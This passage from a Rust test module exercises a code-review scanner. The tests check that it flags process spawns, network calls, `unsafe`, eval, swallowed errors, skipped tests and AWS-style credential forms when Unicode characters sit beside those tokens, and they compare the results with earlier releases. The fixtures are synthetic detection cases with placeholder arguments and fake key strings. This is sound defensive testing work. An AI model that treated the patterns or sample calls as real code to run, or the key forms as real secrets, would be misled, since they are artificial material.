        ("CJK ideograph", '\u{5909}'),
        ("katakana ki", '\u{30ad}'),
        ("combining acute", '\u{301}'),
        ("middle dot", '\u{b7}'),
        ("zero width joiner", '\u{200d}'),
    ];

    /// Characters that end a Rust token, each by its name: the compiler's five white space
    /// characters past ASCII, characters outside `XID_Continue` that the compiler refuses there
    /// (U+2003, U+00A0, U+2192) or skips at the top of a file (U+FEFF), and an ASCII blank.
    /// Every release from 0.8.3 to 0.11.2 reports a token beside each, and so does this one
    /// (the floor; a reading that took any character past ASCII for part of a name would not).
    const NAME_ENDS: [(&str, char); 10] = [
        ("next line U+0085", '\u{85}'),
        ("left-to-right mark U+200E", '\u{200e}'),
        ("right-to-left mark U+200F", '\u{200f}'),
        ("line separator U+2028", '\u{2028}'),
        ("paragraph separator U+2029", '\u{2029}'),
        ("em space U+2003", '\u{2003}'),
        ("no-break space U+00A0", '\u{a0}'),
        ("rightwards arrow U+2192", '\u{2192}'),
        ("byte order mark U+FEFF", '\u{feff}'),
        ("blank", ' '),
    ];

    /// The lines of lane UNI's members for the keyword: `unsafe` with a character written
    /// straight before it (`{L}`) or straight after it (`{R}`).
    const KEYWORD_FORMS: [&str; 2] = ["let v = a{L}unsafe;", "let v = unsafe{R}a;"];

    /// The lines of the members of the Rust tokens that hold an identifier a program can import
    /// under a longer name (lane UNI's
    /// eleven name forms and `Err(_) => ()`; lane UNI-3, KI-400): a token of a Rust rule with a
    /// character written straight before it (`{L}`, tokens that begin with a name character) or
    /// straight after it (`{R}`, tokens that end with one), the signal of the rule, and whether
    /// the rule is one of release 0.8.3 (its Rust rules have no swallowed-error match).
    const CONTINUED_FORMS: [(&str, S, bool); 12] = [
        ("let c = a{L}Command::new(x);", S::ProcessSpawn, true),
        ("use a{L}process::Command;", S::ProcessSpawn, true),
        ("let r = a{L}reqwest::get(u);", S::NetworkFetch, true),
        ("let r = a{L}ureq::get(u);", S::NetworkFetch, true),
        ("let s = a{L}TcpStream::connect(a);", S::NetworkFetch, true),
        ("let s = a{L}UdpSocket::bind(a);", S::NetworkFetch, true),
        ("match r { a{L}Err(_) => {} }", S::ErrorSwallowed, false),
        ("match r { a{L}Err(_) => () }", S::ErrorSwallowed, false),
        ("let c = Command::new{R}a(x);", S::ProcessSpawn, true),
        ("use std::process::Command{R}a;", S::ProcessSpawn, true),
        ("let s = TcpStream::connect{R}a(a);", S::NetworkFetch, true),
        ("let s = UdpSocket::bind{R}a(a);", S::NetworkFetch, true),
    ];

    /// The line of `form` with `c` written where it says.
    fn continued(form: &str, c: char) -> String {
        form.replace("{L}", &c.to_string())
            .replace("{R}", &c.to_string())
    }

    /// What the reading of release 0.8.3 (`legacy_hits`, the rules of 0.8.3 a Rust file admits)
    /// finds in the first hunk of `file`.
    fn found_by_0_8_3_reading(file: &ReviewFile) -> Vec<S> {
        let kind = FileKind::of(file);
        released_hits(&file.patch_twin.hunks[0], &kind.legacy_rules())
            .iter()
            .map(|hit| hit.signal)
            .collect()
    }

    /// The third listed floor exception (KI-368), for the keyword alone: a Rust identifier that
    /// continues `unsafe` past ASCII is that identifier, and no reading finds the keyword: not
    /// this version's, not that of release 0.8.3 (`legacy_hits`), not that of 0.8.4
    /// (`Asked::Released`). Every release from 0.8.3 to 0.11.2 reported each of these lines
    /// (measured for `é`, Cyrillic, CJK, a combining mark and the middle dot on the five
    /// binaries, lane UNI's PLAN). Beside a character that ends a Rust token each is still found,
    /// by every reading.
    #[test]
    fn a_token_a_rust_name_goes_on_past_ascii_is_no_token() {
        let released = |file: &ReviewFile| -> Vec<S> {
            let mut found = found_by_0_8_3_reading(file);
            found.extend(found_by_0_8_4(file));
            found
        };
        for form in KEYWORD_FORMS {
            for (name, c) in NAME_GOES_ON {
                let file = added("src/a.rs", &[continued(form, c).as_str()]);
                assert_eq!(signals(&file), [], "KI-368: {form} with the {name}");
                assert_eq!(
                    released(&file),
                    [],
                    "KI-368: the readings of 0.8.3 and 0.8.4, {form} with the {name}"
                );
            }
            for (name, c) in NAME_ENDS {
                let file = added("src/a.rs", &[continued(form, c).as_str()]);
                assert_eq!(
                    signals(&file),
                    [S::UnsafeAdded],
                    "the floor: {form} with the {name}"
                );
                assert!(
                    found_by_0_8_3_reading(&file).contains(&S::UnsafeAdded)
                        && found_by_0_8_4(&file).contains(&S::UnsafeAdded),
                    "the floor, the readings of 0.8.3 and 0.8.4: {form} with the {name}"
                );
            }
        }
        // A real token beside the continued one is found.
        for (name, c) in NAME_GOES_ON {
            let line = format!("let a{c}unsafe = 1; unsafe {{ f() }}");
            assert_eq!(
                signals(&added("src/a.rs", &[line.as_str()])),
                [S::UnsafeAdded],
                "KI-368: the keyword after a name with the {name}"
            );
        }
        // A token that begins with punctuation keeps the ASCII test before it: an attribute
        // after a byte order mark on the first line of a file (the comparison corpus's BOM
        // cases) is a suppression.
        let file = parse("--- /dev/null\n+++ b/src/x.rs\n@@ -0,0 +1,2 @@\n+\u{feff}#[allow(dead_code)]\n+fn f() {}\n")
            .unwrap()
            .remove(0);
        assert_eq!(
            file_evidence(&file)
                .iter()
                .map(|e| (e.signal, e.line))
                .collect::<Vec<_>>(),
            [(S::CheckSuppressed, 1)],
            "the floor: #[allow( after a byte order mark"
        );
        // OD-E's white space past ASCII ends the name `unsafe`; the keyword after it is found.
        assert_eq!(
            signals(&added(
                "src/a.rs",
                &["let r#unsafe\u{200e}= 1; unsafe { f() }"]
            )),
            [S::UnsafeAdded],
            "the floor: the keyword after r#unsafe and a left-to-right mark"
        );
    }

    /// KI-400 (lane UNI-3): a token of a Rust rule that holds an identifier a program can import
    /// under a longer name (a type, a module, a crate, a variant: `Command::new`,
    /// `process::Command`, `reqwest::`, `ureq::`, `TcpStream::connect`, `UdpSocket::bind`,
    /// `Err(_) => {}`, `Err(_) => ()`) is read with the ASCII boundary of 0.11.2, beside every
    /// character past ASCII: a letter, a mark, a joiner, a digit, a connector, white space or a
    /// symbol. It is found by this version's reading and by those of 0.8.3 and 0.8.4 where that
    /// release had the rule, as by every release from 0.8.3 to 0.11.2. The earlier join hid
    /// matches where the adjacent character continued the identifier. The whitespace and symbol
    /// controls were already reported. Such a longer name may be an alias of the flagged item
    /// (the member below) or an unrelated name: the line alone cannot tell which. In the ASCII twins (`x` or `_` for the character) the
    /// ASCII name byte blocks the match, as in every release.
    #[test]
    fn a_bindable_rust_name_beside_a_character_past_ascii_is_read() {
        for (form, signal, of_0_8_3) in CONTINUED_FORMS {
            for (name, c) in NAME_GOES_ON.iter().chain(&BESIDE_A_TOKEN).chain(&NAME_ENDS) {
                let file = added("src/a.rs", &[continued(form, *c).as_str()]);
                assert_eq!(
                    signals(&file),
                    [signal],
                    "KI-400: the released reading: {form} with the {name}"
                );
                if of_0_8_3 {
                    assert!(
                        found_by_0_8_3_reading(&file).contains(&signal)
                            && found_by_0_8_4(&file).contains(&signal),
                        "KI-400: the readings of 0.8.3 and 0.8.4: {form} with the {name}"
                    );
                }
            }
            for twin in ['x', '_'] {
                let file = added("src/a.rs", &[continued(form, twin).as_str()]);
                assert_eq!(
                    signals(&file),
                    [],
                    "the ASCII twin: {form} with an ASCII {twin}"
                );
            }
        }
    }

    /// The items of the first hunk of `file`, as (signal, line): this version's evidence, the
    /// reading of release 0.8.3 (`legacy_hits`) and that of 0.8.4 (`Asked::Released`).
    fn items_by_readings(file: &ReviewFile) -> [Vec<(S, u32)>; 3] {
        let kind = FileKind::of(file);
        let hunk = &file.patch_twin.hunks[0];
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .collect();
        let by_0_8_3: Vec<(S, u32)> = released_hits(hunk, &kind.legacy_rules())
            .iter()
            .map(|hit| (hit.signal, hit.number))
            .collect();
        let by_0_8_4: Vec<(S, u32)> = hunk_matches_in(hunk, kind.language, &rules, Asked::Released)
            .into_iter()
            .map(|(_, signal, number)| (signal, number))
            .collect();
        let now: Vec<(S, u32)> = file_evidence(file)
            .iter()
            .map(|e| (e.signal, e.line))
            .collect();
        [now, by_0_8_3, by_0_8_4]
    }

    /// The readers' alias forms of KI-400 (lane UNI-2, row 5): a label, the line that binds the
    /// longer name, the line that uses it (calls, a type annotation and a match arm), the signal,
    /// and whether release 0.8.3 had the rule.
    const ALIAS_FORMS: [(&str, &str, &str, S, bool); 8] = [
        (
            "Command::new, an alias of the type",
            "use std::process::Command as 本Command;",
            "pub fn f() { let _ = 本Command::new(\"sh\").status(); }",
            S::ProcessSpawn,
            true,
        ),
        (
            "process::Command, an alias of the module",
            "use std::process as 本process;",
            "pub fn f(_: 本process::Command) {}",
            S::ProcessSpawn,
            true,
        ),
        (
            "reqwest::, an alias of the crate",
            "use reqwest as 本reqwest;",
            "pub fn f() { 本reqwest::blocking::get(\"u\"); }",
            S::NetworkFetch,
            true,
        ),
        (
            "ureq::, an alias of the crate",
            "use ureq as 本ureq;",
            "pub fn f() { 本ureq::get(\"u\"); }",
            S::NetworkFetch,
            true,
        ),
        (
            "TcpStream::connect, an alias of the type",
            "use std::net::TcpStream as 本TcpStream;",
            "pub fn f() { let _ = 本TcpStream::connect(\"a:1\"); }",
            S::NetworkFetch,
            true,
        ),
        (
            "UdpSocket::bind, an alias of the type",
            "use std::net::UdpSocket as 本UdpSocket;",
            "pub fn f() { let _ = 本UdpSocket::bind(\"a:1\"); }",
            S::NetworkFetch,
            true,
        ),
        (
            "Err(_) => {}, an alias of the variant",
            "use std::result::Result::Err as 本Err;",
            "pub fn f(r: Result<(), ()>) { match r { Ok(_) => {} 本Err(_) => {} } }",
            S::ErrorSwallowed,
            false,
        ),
        (
            "process::Command, a re-export under a longer name",
            "mod process { pub use std::process::Command as Command本; }",
            "pub fn f() { let _ = process::Command本::new(\"sh\").status(); }",
            S::ProcessSpawn,
            true,
        ),
    ];

    /// KI-400, the readers' cases by name (lane UNI-2, row 5): a Rust line that uses a name that
    /// goes on past ASCII, bound by `use … as` or re-exported under a longer name. The fixtures
    /// include calls, a type annotation and a match arm. rustc 1.99.1 accepts each file (lane
    /// UNI-2's measurement, `logs/r5-rustc.log`); the rustc check used local stand-ins for
    /// reqwest and ureq. The published 0.11.1 and the 0.11.2 candidate report the line using the
    /// longer name, alone and after its declaration (lane UNI-3's probe `alias-1.txt`); lane
    /// UNI's join reported nothing on that line. Each is found on its line by this version's
    /// reading and, where 0.8.3 had the rule, by those of 0.8.3 and 0.8.4. In the ASCII twins, X
    /// blocks the match at the tested end of the token. (`X` is written for `本`; the ASCII
    /// boundary's own gap, KI-399.) The plain use is read. The keyword is not a name: `本unsafe`
    /// raises nothing.
    #[test]
    fn the_readers_rust_uses_of_longer_names_past_ascii_are_reported() {
        let on = |found: &[(S, u32)], item: (S, u32)| found.contains(&item);
        for (label, alias, call, signal, of_0_8_3) in ALIAS_FORMS {
            for (lines, at) in [(vec![call], 2), (vec![alias, call], 3)] {
                let [now, by_0_8_3, by_0_8_4] = items_by_readings(&added("src/a.rs", &lines));
                let item = (signal, at);
                assert!(
                    on(&now, item),
                    "KI-400: {label}: the use on line {at} ({} lines)",
                    lines.len()
                );
                if of_0_8_3 {
                    assert!(
                        on(&by_0_8_3, item) && on(&by_0_8_4, item),
                        "KI-400: the readings of 0.8.3 and 0.8.4: {label}: the use on line {at}"
                    );
                }
                let twin: Vec<String> = lines.iter().map(|l| l.replace('本', "X")).collect();
                let twin: Vec<&str> = twin.iter().map(String::as_str).collect();
                let [now, ..] = items_by_readings(&added("src/a.rs", &twin));
                assert!(
                    !on(&now, item),
                    "the ASCII twin: {label}: the use on line {at} with an ASCII X"
                );
                let plain: Vec<String> = lines.iter().map(|l| l.replace('本', "")).collect();
                let plain: Vec<&str> = plain.iter().map(String::as_str).collect();
                let [now, ..] = items_by_readings(&added("src/a.rs", &plain));
                assert!(
                    on(&now, item),
                    "the plain use: {label}: the use on line {at}"
                );
            }
        }
        assert_eq!(
            signals(&added(
                "src/a.rs",
                &[
                    "pub static 本unsafe: u8 = 1;",
                    "pub fn f() -> u8 { 本unsafe }"
                ]
            )),
            [],
            "KI-368: 本unsafe is a name, never the keyword"
        );
    }

    /// The floor for the Rust rules whose tokens hold an identifier a program can import under a
    /// longer name (KI-400, lane UNI-3), held
    /// against generated hunks and a reference of this module's own: each line puts a token of
    /// those rules between neighbours drawn from ASCII bytes and the characters past ASCII of
    /// [`NAME_GOES_ON`], [`BESIDE_A_TOKEN`] and [`NAME_ENDS`] (letters, marks, joiners, digits,
    /// connectors, white space, symbols), on either side, sometimes after a raw identifier
    /// (`r#unsafe`, `r#x`). The reference is the ASCII boundary of 0.8.3 to 0.11.2 written out
    /// here ([`token_of_0_8_3`], not [`token_in`]) over the line as it is (the lines hold no
    /// string or comment). Every item it finds is found in the evidence, as a created file and
    /// as added lines, and, for the rules release 0.8.3 had, by the readings of 0.8.3 and 0.8.4:
    /// for these signals this version reports what 0.11.2 reported beside characters past ASCII.
    /// Lane UNI's join (a character past ASCII that goes on a name taken for part of it) loses
    /// items the reference keeps.
    #[test]
    fn the_released_reading_of_rust_names_holds_beside_characters_past_ascii() {
        const ASCII: [char; 7] = [' ', '(', 'x', '_', '.', '=', ':'];
        const PREFIX: [&str; 5] = ["a", "let r = a", "r#unsafe", "r#x", "f(r#unsafe "];
        const TOKENS: [(&str, &str, S, bool); 8] = [
            ("Command::new", "(x);", S::ProcessSpawn, true),
            ("process::Command", ";", S::ProcessSpawn, true),
            ("reqwest::", "get(u);", S::NetworkFetch, true),
            ("ureq::", "get(u);", S::NetworkFetch, true),
            ("TcpStream::connect", "(a);", S::NetworkFetch, true),
            ("UdpSocket::bind", "(a);", S::NetworkFetch, true),
            ("Err(_) => {}", " }", S::ErrorSwallowed, false),
            ("Err(_) => ()", " }", S::ErrorSwallowed, false),
        ];
        let past_ascii: Vec<char> = NAME_GOES_ON
            .iter()
            .chain(&BESIDE_A_TOKEN)
            .chain(&NAME_ENDS)
            .map(|(_, c)| *c)
            .filter(|c| !c.is_ascii())
            .collect();
        let mut seed = 0x5EED_0400_0368_0003_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let (mut kept, mut beside_past_ascii, mut beside_a_name_character) = (0, 0, 0);
        for case in 0..3000 {
            let count = 1 + next(6);
            let (mut lines, mut cases) = (Vec::new(), Vec::new());
            for _ in 0..count {
                let (token, tail, signal, of_0_8_3) = TOKENS[next(TOKENS.len())];
                let mut neighbour = || {
                    if next(3) == 0 {
                        ASCII[next(ASCII.len())]
                    } else {
                        past_ascii[next(past_ascii.len())]
                    }
                };
                let (left, right) = (neighbour(), neighbour());
                let ends_in_name = token.ends_with(|c: char| c.is_ascii_alphanumeric());
                let right = if ends_in_name {
                    right.to_string()
                } else {
                    String::new()
                };
                let prefix = PREFIX[next(PREFIX.len())];
                let line = format!("{prefix}{left}{token}{right}{tail}");
                let named = (!left.is_ascii() && crate::lexical::continues_rust_name(left))
                    || right
                        .chars()
                        .next()
                        .is_some_and(|c| !c.is_ascii() && crate::lexical::continues_rust_name(c));
                cases.push((
                    token,
                    signal,
                    of_0_8_3,
                    !line.is_ascii(),
                    named,
                    token_of_0_8_3(&line, token),
                ));
                lines.push(line);
            }
            let refs: Vec<&str> = lines.iter().map(String::as_str).collect();
            let (file, first) = if case % 2 == 0 {
                (created("src/a.rs", &refs), 1)
            } else {
                (added("src/a.rs", &refs), 2)
            };
            let [evidence, by_0_8_3, by_0_8_4] = items_by_readings(&file);
            for (at, (token, signal, of_0_8_3, past, named, ascii)) in cases.into_iter().enumerate()
            {
                if !ascii {
                    continue;
                }
                let item = (signal, u32::try_from(at).unwrap() + first);
                kept += 1;
                beside_past_ascii += usize::from(past);
                beside_a_name_character += usize::from(named);
                assert!(
                    evidence.contains(&item),
                    "KI-400, the floor: {token} on line {} ({} bytes)",
                    item.1,
                    lines[at].len()
                );
                if of_0_8_3 {
                    assert!(
                        by_0_8_3.contains(&item) && by_0_8_4.contains(&item),
                        "KI-400, the readings of 0.8.3 and 0.8.4: {token} on line {} ({} bytes)",
                        item.1,
                        lines[at].len()
                    );
                }
            }
        }
        assert!(
            kept > 3000 && beside_past_ascii > 2500 && beside_a_name_character > 1500,
            "{kept} kept, {beside_past_ascii} beside a character past ASCII, \
             {beside_a_name_character} beside one that goes on a name"
        );
    }

    /// The left side of the third floor exception is anchored (lane UNI, ruling 1 row 2; Vesper
    /// and the Claude reviewer, round 1): a character that goes on a name but cannot start one
    /// (U+0301, U+0660, U+203F, U+200D, U+00B7), after a character that is no part of a name,
    /// begins no name, and the token after it stands. The compiler refuses such a line as
    /// written ("unknown start of token"), but a `.rs` template is executable once a generator
    /// takes the mark away (rustc 1.99.1 accepts the line without it), so its token is a finding.
    /// Releases 0.8.3, 0.10.0, 0.11.0, 0.11.1 and the 0.11.2 release candidate report each of
    /// these lines; the build of round 1 (`635312be`) did not. A run of such characters that a
    /// character able to start a name began is one identifier, and its token is none.
    #[test]
    fn a_mark_that_begins_no_name_leaves_the_token_standing() {
        for (label, line, signal) in [
            (
                "a combining acute",
                "x; \u{301}unsafe { f() }",
                S::UnsafeAdded,
            ),
            (
                "a combining acute, no blank",
                "x;\u{301}unsafe { f() }",
                S::UnsafeAdded,
            ),
            (
                "two combining acutes",
                "x; \u{301}\u{301}unsafe { f() }",
                S::UnsafeAdded,
            ),
            (
                "an Arabic-Indic digit",
                "x; \u{660}unsafe { f() }",
                S::UnsafeAdded,
            ),
            (
                "a zero width joiner",
                "x; \u{200d}unsafe { f() }",
                S::UnsafeAdded,
            ),
            ("a middle dot", "f(\u{b7}unsafe { g() })", S::UnsafeAdded),
            (
                "a combining acute",
                "let c = \u{301}Command::new(x);",
                S::ProcessSpawn,
            ),
            (
                "an undertie",
                "let c = \u{203f}Command::new(x);",
                S::ProcessSpawn,
            ),
            (
                "a mark at the line's start",
                "\u{301}unsafe { f() }",
                S::UnsafeAdded,
            ),
            (
                "the template with its mark taken away",
                "x; unsafe { f() }",
                S::UnsafeAdded,
            ),
        ] {
            assert_eq!(
                signals(&added("src/a.rs", &[line])),
                [signal],
                "KI-368: a token after {label} that begins no name"
            );
        }
        for (label, line) in [
            ("e and a combining acute", "let e\u{301}unsafe = 1;"),
            (
                "x, a digit and a combining acute",
                "let x9\u{301}unsafe = 1;",
            ),
            (
                "a letter, a joiner and a mark",
                "let a\u{200d}\u{301}unsafe = 1;",
            ),
            (
                "an earlier name and two marks",
                "let unsafe\u{301}\u{301}unsafe = 1;",
            ),
            ("an underscore and an undertie", "let _\u{203f}unsafe = 1;"),
        ] {
            assert_eq!(
                signals(&added("src/a.rs", &[line])),
                [],
                "KI-368: a token in one name begun by {label}"
            );
        }
    }

    /// Lane UNI's evidence list (KI-368): 33 added lines that each hold a name going on past
    /// ASCII into `unsafe` (`x0éunsafe`), then a real unsafe block on line 35. Every release from
    /// 0.8.3 to 0.11.2 lists 32 false items and leaves line 35 out (measured on the five
    /// binaries); now line 35 is the one item, and the list is whole.
    #[test]
    fn names_that_go_on_past_ascii_push_no_real_item_off_the_list() {
        let mut lines: Vec<String> = (0..33)
            .map(|i| format!("let x{i}\u{e9}unsafe = {i};"))
            .collect();
        lines.push("unsafe { f() }".to_owned());
        let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
        let ranked = crate::rank::RankedFile::scored(&added("src/a.rs", &lines));
        let listed: Vec<(S, u32)> = ranked.evidence.iter().map(|e| (e.signal, e.line)).collect();
        assert_eq!(listed, [(S::UnsafeAdded, 35)], "KI-368: the list");
        assert!(!ranked.evidence_truncated, "KI-368: {listed:?}");
    }

    /// What stays of KI-368, stated and pinned (lane UNI, ruling 0 row 5): the secret rows read the
    /// line as written, strings and comments too, and keep their ASCII boundary, because a
    /// credential written straight after a letter past ASCII in a string or a comment is
    /// plausibly real (prose in Japanese or Chinese has no spaces), and a hunk can begin inside a
    /// string. So a credential form inside a Rust identifier that goes on past ASCII is a
    /// `secret_like` item, and 33 such lines still push a real item off the list of 32 (measured
    /// on the five binaries for the item; the list as below). Beside it, the forms in a string,
    /// in a comment and in a hunk that begins inside a string are found, as by every release.
    ///
    /// The limit is the secret rows' ASCII boundary, not names past ASCII (lane UNI-2's PLAN,
    /// seven binaries; ruling 0 row 7): since 0.8.3 a prefix is read after any byte that is not
    /// an ASCII letter or digit, so after an ASCII `_` inside a name (`x_` and a form) it is read
    /// exactly as after `é`, the 33-line displacement included. A 0.11.2 form of exact length
    /// that a letter past ASCII ends (`é` after the run) is read as well.
    #[test]
    fn a_credential_form_after_a_letter_past_ascii_is_still_read_stated() {
        let akia = format!("{}{}{}", "AK", "IA", "Q".repeat(16));
        let exact_form = format!("{}{}{}", "AS", "IA", "Q".repeat(16));
        let kana = "\u{30ad}\u{30fc}\u{306f}";
        for (label, lines, line) in [
            (
                "an identifier (the stated limit)",
                vec![format!("let \u{e9}{akia} = 1;")],
                2,
            ),
            (
                "an identifier after an ASCII underscore (the twin)",
                vec![format!("let x_{akia} = 1;")],
                2,
            ),
            (
                "a 0.11.2 form an e acute ends, in an identifier",
                vec![format!("let {exact_form}\u{e9} = 1;")],
                2,
            ),
            (
                "a string after kana",
                vec![format!("let k = \"{kana}{akia}\";")],
                2,
            ),
            (
                "a comment after ideographs",
                vec![format!("// \u{5909}\u{6570}{akia}")],
                2,
            ),
            (
                "a string after e acute",
                vec![format!("let k = \"\u{e9}{akia}\";")],
                2,
            ),
            (
                "a hunk that begins inside a string",
                vec![format!("{kana}{akia} text"), "\";".to_owned()],
                2,
            ),
        ] {
            let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
            let found: Vec<(S, u32)> = file_evidence(&added("src/a.rs", &lines))
                .iter()
                .map(|e| (e.signal, e.line))
                .collect();
            assert!(
                found.contains(&(S::SecretLike, line)),
                "KI-368: {label}: {found:?} (lines of {} bytes)",
                lines.iter().map(|l| l.len()).sum::<usize>()
            );
        }
        let mut lines: Vec<String> = (0..33)
            .map(|i| format!("let x{i}\u{e9}{akia} = {i};"))
            .collect();
        lines.push("unsafe { f() }".to_owned());
        let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
        let ranked = crate::rank::RankedFile::scored(&added("src/a.rs", &lines));
        assert!(
            ranked.evidence_truncated
                && !ranked
                    .evidence
                    .iter()
                    .any(|e| (e.signal, e.line) == (S::UnsafeAdded, 35)),
            "KI-368, the stated limit: 33 credential forms in names push line 35 off ({} listed)",
            ranked.evidence.len()
        );
        // The ASCII twin: the same with `_` for the letter past ASCII.
        let mut lines: Vec<String> = (0..33).map(|i| format!("let x{i}_{akia} = {i};")).collect();
        lines.push("unsafe { f() }".to_owned());
        let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
        let ranked = crate::rank::RankedFile::scored(&added("src/a.rs", &lines));
        assert!(
            ranked.evidence_truncated
                && !ranked
                    .evidence
                    .iter()
                    .any(|e| (e.signal, e.line) == (S::UnsafeAdded, 35)),
            "KI-368, the ASCII twin: 33 credential forms after `_` push line 35 off ({} listed)",
            ranked.evidence.len()
        );
        // Only forms recognized by 0.8.3 receive its list priority (Astra, round 1 of lane
        // UNI): with a later form in the 33 names, line 35 stays listed; both signals count.
        let later = format!("{}{}{}", "github", "_pat_", "q".repeat(82));
        let mut lines: Vec<String> = (0..33)
            .map(|i| format!("let x{i}\u{e9}{later} = {i};"))
            .collect();
        lines.push("unsafe { f() }".to_owned());
        let lines: Vec<&str> = lines.iter().map(String::as_str).collect();
        let ranked = crate::rank::RankedFile::scored(&added("src/a.rs", &lines));
        assert!(
            ranked.evidence_truncated
                && ranked
                    .evidence
                    .iter()
                    .any(|e| (e.signal, e.line) == (S::UnsafeAdded, 35))
                && ranked
                    .signals
                    .contains(&crate::risk::RiskSignal::Code(S::SecretLike)),
            "KI-368: 33 later credential forms in names keep line 35 listed ({} listed)",
            ranked.evidence.len()
        );
    }

    /// Characters past ASCII written straight before or after a token of a Python, JavaScript or
    /// Go rule (lane UNI-2), each by its name: letters, a combining mark, a middle dot, a joiner,
    /// a digit past ASCII, a connector, a letter number, a letter new in Unicode 18.0.0, the
    /// letters outside `XID_Start` that Go reads as letters, and characters that are no part of a
    /// name (JavaScript's white space past ASCII, an arrow).
    const BESIDE_A_TOKEN: [(&str, char); 16] = [
        ("e acute", '\u{e9}'),
        ("Greek lambda", '\u{3bb}'),
        ("Cyrillic pe", '\u{43f}'),
        ("CJK ideograph", '\u{5909}'),
        ("combining acute", '\u{301}'),
        ("middle dot", '\u{b7}'),
        ("zero width joiner", '\u{200d}'),
        ("Arabic-Indic digit zero", '\u{660}'),
        ("undertie", '\u{203f}'),
        ("Roman numeral one U+2160", '\u{2160}'),
        ("U+0558, a letter new in Unicode 18.0.0", '\u{558}'),
        ("vertical tilde U+2E2F", '\u{2e2f}'),
        ("Greek ypogegrammeni U+037A", '\u{37a}'),
        ("byte order mark U+FEFF", '\u{feff}'),
        ("no-break space U+00A0", '\u{a0}'),
        ("rightwards arrow U+2192", '\u{2192}'),
    ];

    /// The lines of lane UNI-2's members: a path, a token of a rule of that file's language that
    /// reads code with `a` and a character written straight before it (`{L}`, tokens that begin
    /// with a name character) or a character and `a` straight after it (`{R}`, tokens that end
    /// with one), the signal, and whether the rule is one of release 0.8.3 (its table, which
    /// 0.8.4 kept).
    const OTHER_CONTINUED_FORMS: [(&str, &str, S, bool); 26] = [
        (
            "src/a.py",
            "r = a{L}subprocess.run(x)",
            S::ProcessSpawn,
            true,
        ),
        ("src/a.py", "a{L}os.system(c)", S::ProcessSpawn, true),
        ("src/a.py", "a{L}os.execv(p, a)", S::ProcessSpawn, true),
        ("src/a.py", "r = a{L}requests.get(u)", S::NetworkFetch, true),
        (
            "src/a.py",
            "r = urllib.request{R}a.urlopen(u)",
            S::NetworkFetch,
            true,
        ),
        (
            "src/a.py",
            "c = http.client{R}a.HTTPConnection(h)",
            S::NetworkFetch,
            true,
        ),
        ("src/a.py", "x = a{L}eval(y)", S::DynamicEval, true),
        ("src/a.py", "m = a{L}__import__(n)", S::DynamicEval, true),
        ("src/a.py", "@a{L}pytest.mark.skip", S::TestSkipped, false),
        (
            "src/a.py",
            "a{L}self.assertTrue(True)",
            S::TrivialAssert,
            false,
        ),
        ("src/a.py", "a{L}assert True", S::TrivialAssert, false),
        (
            "src/a.py",
            "raise NotImplementedError{R}a",
            S::StubAdded,
            false,
        ),
        ("src/a.js", "a{L}execSync(c);", S::ProcessSpawn, true),
        (
            "src/a.js",
            "const p = child_process{R}a.exec;",
            S::ProcessSpawn,
            true,
        ),
        (
            "src/a.js",
            "const p = a{L}require(\"child_process\");",
            S::ProcessSpawn,
            true,
        ),
        ("src/a.js", "const r = a{L}fetch(u);", S::NetworkFetch, true),
        (
            "src/a.js",
            "const r = new XMLHttpRequest{R}a();",
            S::NetworkFetch,
            true,
        ),
        ("src/a.js", "x = a{L}eval(y);", S::DynamicEval, true),
        ("src/a.js", "a{L}it.skip(n, f);", S::TestSkipped, false),
        ("src/a.ts", "a{L}assert(true);", S::TrivialAssert, false),
        ("src/a.ts", "x = a{L}eval(y);", S::DynamicEval, true),
        (
            "src/a.go",
            "c := a{L}exec.Command(y)",
            S::ProcessSpawn,
            true,
        ),
        ("src/a.go", "r, e := a{L}http.Get(u)", S::NetworkFetch, true),
        (
            "src/a.go",
            "c, e := a{L}net.Dial(n, a)",
            S::NetworkFetch,
            true,
        ),
        ("src/a.go", "a{L}t.Skip(r)", S::TestSkipped, false),
        ("src/a.go", "_ = err{R}a", S::ErrorSwallowed, false),
    ];

    /// What the reading of release 0.8.4 (the table of 0.8.3, [`RELEASED_RULES`]) finds in the
    /// first hunk of `file`.
    fn found_by_0_8_4(file: &ReviewFile) -> Vec<S> {
        let kind = FileKind::of(file);
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .collect();
        hunk_matches_in(
            &file.patch_twin.hunks[0],
            kind.language,
            &rules,
            Asked::Released,
        )
        .into_iter()
        .map(|(_, signal, _)| signal)
        .collect()
    }

    /// KI-379, a stated limit (lane UNI-2, ruling 1): in Python, JavaScript, TypeScript and Go a
    /// token after or before a character past ASCII is read, whatever the character, by this
    /// version's reading and by that of release 0.8.4 (the table of 0.8.3), as in every release:
    /// any name in these languages can be bound to any callable, module or receiver, so a longer
    /// name the line alone shows may be the genuine call (an alias, a renamed receiver) or an
    /// unrelated name; a join would hide the first (the readers' cases below). In the ASCII twin
    /// (`x` for the character) the preceding ASCII `x` blocks the match: the ASCII boundary's own
    /// gap.
    #[test]
    fn a_token_beside_a_letter_past_ascii_is_read_in_python_js_and_go() {
        for (path, form, signal, of_0_8_3) in OTHER_CONTINUED_FORMS {
            for (name, c) in BESIDE_A_TOKEN {
                let file = added(path, &[continued(form, c).as_str()]);
                assert_eq!(
                    signals(&file),
                    [signal],
                    "KI-379, the stated limit: {path}: {form} with the {name}"
                );
                if of_0_8_3 {
                    assert!(
                        found_by_0_8_4(&file).contains(&signal),
                        "KI-379, the reading of 0.8.4: {path}: {form} with the {name}"
                    );
                }
            }
            let file = added(path, &[continued(form, 'x').as_str()]);
            assert_eq!(
                signals(&file),
                [],
                "the ASCII twin: {path}: {form} with an ASCII x"
            );
        }
        for (path, form) in [
            ("src/a.py", "a{L}def test_x(): pass"),
            ("src/a.js", "a{L}it(n, f);"),
        ] {
            for (name, c) in BESIDE_A_TOKEN {
                let file = removed(path, &[continued(form, c).as_str()]);
                assert_eq!(
                    signals(&file),
                    [S::TestRemoved],
                    "KI-379, the stated limit: {path}: {form} with the {name}"
                );
                assert!(
                    found_by_0_8_4(&file).contains(&S::TestRemoved),
                    "KI-379, the reading of 0.8.4: {path}: {form} with the {name}"
                );
            }
